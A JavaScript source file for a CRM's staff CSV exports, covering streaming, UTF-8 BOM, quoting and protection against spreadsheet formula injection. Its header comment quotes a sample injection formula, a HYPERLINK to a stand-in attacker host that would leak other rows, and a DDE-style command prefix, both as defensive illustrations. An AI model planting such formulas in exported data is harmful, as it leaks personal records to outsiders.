// CSV files for staff to open in a spreadsheet (§9.4 "Export CSV"). One writer for every
// export, so every file (the five Data downloads in services/exports.js today: inquiries,
// contacts, field entries, projects, hosting costs) shares the same three guarantees:
//
// 1. RFC 4180: fields separated by commas, lines ended by CRLF, and a field quoted
//    (with its own quotes doubled) whenever it holds a comma, a quote, CR or LF, so a
//    message with line breaks stays one cell.
// 2. UTF-8 with a byte-order mark. Excel on Windows and macOS reads a CSV without a BOM
//    in the local legacy code page, which garbles names with accents or macrons and
//    "smart" quotes pasted into messages; the BOM is the one signal it honours. Other
//    programs (Numbers, LibreOffice, Google Sheets, Python's utf-8-sig) skip it.
// 3. Formula neutralization (OWASP "CSV injection"). Spreadsheet programs treat a cell
//    that starts with =, +, - or @ as a formula, and Excel also strips a leading tab or
//    carriage return before deciding, so "\t=cmd|..." still runs. Everything in these
//    files was typed by a visitor into a public form, so a message like
//    =HYPERLINK("https://evil.example/?"&A2, "Click") would, once an admin opened the
//    export, send other rows to a stranger or start a program (DDE). Every text cell
//    that starts with one of those characters gets a leading apostrophe, which every
//    spreadsheet reads as "this is text".
//    A cell can also start inside a value. Excel opens a .csv with the computer's own
//    list separator, which is ";" in most of Europe and Latin America. It then splits
//    each line at every ";", and a quote counts as CSV syntax only at the start of one
//    of those pieces, so a line break inside a quoted message ends the row there too.
//    A visitor's "Jane;=HYPERLINK(...)" would put "=HYPERLINK(...)" in a cell of its
//    own, and quoting the field would not stop that unless it was the first in the row.
//    So the apostrophe also goes after every ";" and every line break that a trigger
//    character follows (OWASP: "take care of the field separator").
//    The trade-off: a genuine value such as a phone number "+677 7412345", a bullet
//    "- volunteer" or a handle "@srca" keeps that apostrophe in the file and, depending
//    on the program, on screen; anyone re-importing the file must strip it. Values the
//    app itself computes as numbers (ids, counts) are written unchanged, because a JS
//    number can't hold a formula. We accept the cosmetic cost: the files are opened by
//    double-click on staff laptops, and a stray apostrophe is visible and harmless while
//    a formula is neither. Quoting alone would not help: the quotes are CSV syntax and
//    are gone before the spreadsheet looks at the cell. The same cost applies to each
//    line of a message that starts with "-" (a bullet), and to the text after a ";".
//
// Files are streamed (§9.4 exports can grow with the CRM): rows come from a Postgres
// cursor in batches and are written as they arrive, with the response's backpressure
// respected, so memory stays flat whatever the row count.
//
// Who calls it: routes/admin/data.js (POST /admin/data/download/:kind) calls sendCsv
// with the columns and the cursorRows generator that services/exports.js builds. This
// file has no database access of its own beyond running the cursor it is given, and no
// idea what the rows mean: what goes into a file is decided in exports.js.

import { randomBytes } from 'node:crypto';
import { Readable } from 'node:stream';
import { pipeline } from 'node:stream/promises';

/** The UTF-8 byte-order mark (EF BB BF once encoded). */
export const BOM = '﻿';

/** RFC 4180 line ending. */
export const CRLF = '\r\n';

/** First characters that make a spreadsheet evaluate a cell (see the header). */
export const FORMULA_TRIGGERS = Object.freeze(['=', '+', '-', '@', '\t', '\r']);

// Rows are joined into chunks of about this many characters before each write: one
// write per row would mean thousands of tiny writes through compression for a big file.
const CHUNK_CHARS = 16 * 1024;

// Rows fetched per round trip from a cursor. Large enough that a few thousand CRM rows
// take a handful of fetches, small enough that a batch is a few hundred kilobytes.
const DEFAULT_BATCH = 500;

// A place inside a value where a spreadsheet using ";" as its separator starts a new
// cell (after a ";" or a line break) and the next character would start a formula.
const INNER_CELL_START = /(?<=[;\r\n])(?=[=+\-@\t\r])/g;

/**
 * The text with an apostrophe wherever a spreadsheet would read a formula: at the
 * start, and after a ";" or a line break (see the header, point 3).
 * @param {string} text
 * @returns {string}
 */
export function neutralizeFormula(text) {
  const start = text.length > 0 && FORMULA_TRIGGERS.includes(text[0]) ? `'${text}` : text;
  return start.replace(INNER_CELL_START, "'");
}

/**
 * One value as CSV field text: neutralized, then quoted if RFC 4180 requires it.
 * null and undefined are empty; booleans are "Yes"/"No" (staff read these files, and
 * TRUE/FALSE is spreadsheet jargon, §2.9); numbers the app computed are written as is.
 * @param {unknown} value
 * @returns {string}
 */
export function csvCell(value) {
  if (value === null || value === undefined) return '';
  if (typeof value === 'boolean') return value ? 'Yes' : 'No';
  if (typeof value === 'number') return Number.isFinite(value) ? String(value) : '';
  if (typeof value === 'bigint') return value.toString();
  const text = neutralizeFormula(value instanceof Date ? value.toISOString() : String(value));
  return /[",\r\n]/.test(text) ? `"${text.replace(/"/g, '""')}"` : text;
}

/**
 * One CSV line, CRLF included.
 * @param {unknown[]} values
 * @returns {string}
 */
export function csvRow(values) {
  return values.map(csvCell).join(',') + CRLF;
}

/**
 * @typedef {object} CsvColumn
 * @property {string} header                 the heading in the first line (plain words)
 * @property {string} [key]                  read row[key] …
 * @property {(row: any) => unknown} [value] … or compute the cell from the row
 */

// A column reads row[key], or computes its cell from the whole row.
function cellValue(column, row) {
  return column.value ? column.value(row) : row[column.key];
}

/**
 * The file as text chunks: the BOM and header line first, then the rows.
 * @param {CsvColumn[]} columns
 * @param {Iterable<object>|AsyncIterable<object>} rows
 * @returns {AsyncGenerator<string>}
 */
export async function* csvChunks(columns, rows) {
  // Small rows are joined into one chunk of about CHUNK_CHARS before it is yielded;
  // pipeline() in sendCsv waits for the response to drain before asking for the next.
  let buffer = BOM + csvRow(columns.map((c) => c.header));
  for await (const row of rows) {
    buffer += csvRow(columns.map((c) => cellValue(c, row)));
    if (buffer.length >= CHUNK_CHARS) {
      yield buffer;
      buffer = '';
    }
  }
  if (buffer) yield buffer;
}

/**
 * The whole file as one string, for small files and tests. Exports use sendCsv.
 * @param {CsvColumn[]} columns
 * @param {Iterable<object>} rows
 * @returns {Promise<string>}
 */
export async function toCsv(columns, rows) {
  let out = '';
  for await (const chunk of csvChunks(columns, rows)) out += chunk;
  return out;
}

// Generated names only (see csvFilename), so the header needs no RFC 6266 encoding and
// can't carry a quote or line break into Content-Disposition.
const SAFE_FILENAME = /^[A-Za-z0-9][A-Za-z0-9._-]{0,120}\.csv$/;

/**
 * A download name such as "srca-crm-records-2026-12-01.csv".
 * @param {...string} parts lower-case words and an ISO date
 */
export function csvFilename(...parts) {
  const name = `${parts.join('-')}.csv`;
  if (!SAFE_FILENAME.test(name)) throw new Error(`Unsafe CSV file name: ${name}`);
  return name;
}

/**
 * Stream a CSV download to the response. Resolves with the number of data rows once
 * the last byte is handed to the connection; rejects if the person cancels the
 * download (ERR_STREAM_PREMATURE_CLOSE) or the rows fail, after which the response
 * is destroyed rather than ended, so a browser reports the download as failed instead
 * of saving a file that silently stops partway.
 * @param {import('express').Response} res
 * @param {{ filename: string, columns: CsvColumn[], rows: Iterable<object>|AsyncIterable<object> }} opts
 * @returns {Promise<number>}
 */
export async function sendCsv(res, { filename, columns, rows }) {
  if (!SAFE_FILENAME.test(filename)) throw new Error(`Unsafe CSV file name: ${filename}`);
  let count = 0;
  // Counts the data rows as they pass, for the caller's log or audit.
  async function* counted() {
    for await (const row of rows) {
      count += 1;
      yield row;
    }
  }
  res.status(200).set({
    'Content-Type': 'text/csv; charset=utf-8',
    'Content-Disposition': `attachment; filename="${filename}"`,
    // Personal data: never kept by a shared cache or the browser's back button.
    'Cache-Control': 'private, no-store',
  });
  // pipeline() ends the response after the last chunk, and destroys it if the rows throw
  // or the person cancels, so a half file is never saved as if it were complete.
  await pipeline(Readable.from(csvChunks(columns, counted())), res);
  return count;
}

/**
 * Rows of a Knex query read through a server-side cursor, a batch per round trip.
 * Must run inside a transaction (a cursor lives until the transaction ends, which also
 * closes it if the consumer stops early). Run that transaction REPEATABLE READ when a
 * count taken first must match the rows exactly.
 *
 * The cursor name and batch size are put into the SQL as text because Postgres can't
 * bind identifiers or FETCH counts; both are generated or checked here, never taken
 * from a request. The query's own values stay bound parameters.
 * @param {import('knex').Knex.Transaction} trx
 * @param {import('knex').Knex.QueryBuilder} query
 * @param {{ batchSize?: number }} [opts]
 * @returns {AsyncGenerator<object>}
 */
export async function* cursorRows(trx, query, { batchSize = DEFAULT_BATCH } = {}) {
  if (!Number.isInteger(batchSize) || batchSize < 1 || batchSize > 10_000) throw new Error('cursorRows: batchSize must be 1-10000');
  // A random cursor name (12 hex characters): safe to put in the SQL text, and two
  // downloads on one connection can never collide.
  const name = `csv_${randomBytes(6).toString('hex')}`;
  const { sql, bindings } = query.toSQL();
  await trx.raw(`declare ${name} no scroll cursor for ${sql}`, bindings);
  // Fetch a batch at a time; a batch shorter than asked means the cursor is exhausted.
  for (;;) {
    const { rows } = await trx.raw(`fetch forward ${batchSize} from ${name}`);
    yield* rows;
    if (rows.length < batchSize) return;
  }
}
